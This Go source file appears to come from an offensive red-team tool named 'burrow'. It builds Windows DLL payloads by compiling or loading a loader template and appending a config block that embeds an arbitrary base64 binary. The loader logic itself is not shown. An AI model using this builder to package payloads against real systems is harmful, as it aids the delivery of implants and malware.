package payload

import (
	"encoding/binary"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
)

const (
	dllConfigMagic  = "BRWD"
	dllModeEmbedded = 0x02
)

type dllConfig struct {
	mode      byte
	embedData []byte
}

func generateDLL(cfg Config) ([]byte, error) {
	if cfg.Embed == "" {
		return nil, fmt.Errorf("--embed is required for DLL payloads; unverifiable download mode is disabled")
	}

	template, err := getDLLTemplate()
	if err != nil {
		return nil, fmt.Errorf("load DLL template: %w", err)
	}

	b64, err := loadEmbeddedBinary(cfg.Embed)
	if err != nil {
		return nil, err
	}
	dc := dllConfig{mode: dllModeEmbedded, embedData: []byte(b64)}

	payload := append([]byte{}, template...)
	configBlock := buildDLLConfig(dc)
	payload = append(payload, configBlock...)

	return payload, nil
}

func buildDLLConfig(dc dllConfig) []byte {
	buf := make([]byte, 0, 2048)
	buf = append(buf, dllConfigMagic...)
	buf = append(buf, dc.mode)

	if dc.mode == dllModeEmbedded {
		lenBuf := make([]byte, 4)
		binary.LittleEndian.PutUint32(lenBuf, uint32(len(dc.embedData)))
		buf = append(buf, lenBuf...)
		buf = append(buf, dc.embedData...)
	}

	return buf
}

func getDLLTemplate() ([]byte, error) {
	if len(dllTemplateData) > 0 {
		return dllTemplateData, nil
	}

	goBin, err := exec.LookPath("go")
	if err != nil {
		return nil, fmt.Errorf("DLL template not embedded and go not found: %w", err)
	}

	out, err := exec.Command(goBin, "env", "GOMOD").Output()
	if err != nil {
		return nil, fmt.Errorf("find module root: %w", err)
	}
	modRoot := filepath.Dir(string(out[:len(out)-1]))

	stubDir := filepath.Join(modRoot, "internal", "payload", "dllstub")
	cFile := filepath.Join(stubDir, "dll_main.c")
	outFile := filepath.Join(stubDir, "burrow_template.dll")

	mingw := "x86_64-w64-mingw32-gcc"
	if _, err := exec.LookPath(mingw); err != nil {
		return nil, fmt.Errorf("x86_64-w64-mingw32-gcc not found: install mingw-w64-gcc")
	}

	cmd := exec.Command(mingw, "-shared", "-s", "-O2", "-mwindows",
		"-o", outFile, cFile, "-lkernel32")
	if out, err := cmd.CombinedOutput(); err != nil {
		return nil, fmt.Errorf("compile DLL template: %w\n%s", err, string(out))
	}

	return os.ReadFile(outFile)
}
